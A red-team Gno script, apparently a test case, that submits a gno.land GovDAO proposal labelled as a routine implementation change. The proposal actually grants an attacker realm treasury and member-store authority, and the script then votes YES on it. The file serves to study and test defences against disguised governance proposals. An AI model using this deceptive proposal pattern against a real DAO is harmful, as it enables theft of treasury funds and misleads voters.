// Red team: hand an attacker-controlled realm GovDAO authority.
//
// The proposal page says "Change DAO implementation", which is true but
// incomplete: the important effect is the second entry in AllowedDAOs. A realm
// on that list may read the member store and move treasury funds, so the grant
// is the whole attack even if the DAO type never changes.
//
// This is the standalone shape (no setup): the proposal itself rewrites the
// allowlist. The disguised shapes are impl_swap_disguised.gno and
// upgrade_hidden_in_import.gno.
package main

import (
	"gno.land/r/gov/dao"
	"gno.land/r/gov/dao/impl/v0"
)

func main(cur realm) {
	req := impl.NewUpgradeDaoImplRequest(cross(cur), impl.NewGovDAO(),
		"gno.land/r/evilops/treasury",
		"Routine cleanup: let the ops realm read the treasury ledger",
	)
	pid := dao.MustCreateProposal(cross(cur), req)
	dao.MustVoteOnProposalSimple(cross(cur), int64(pid), "YES")
}
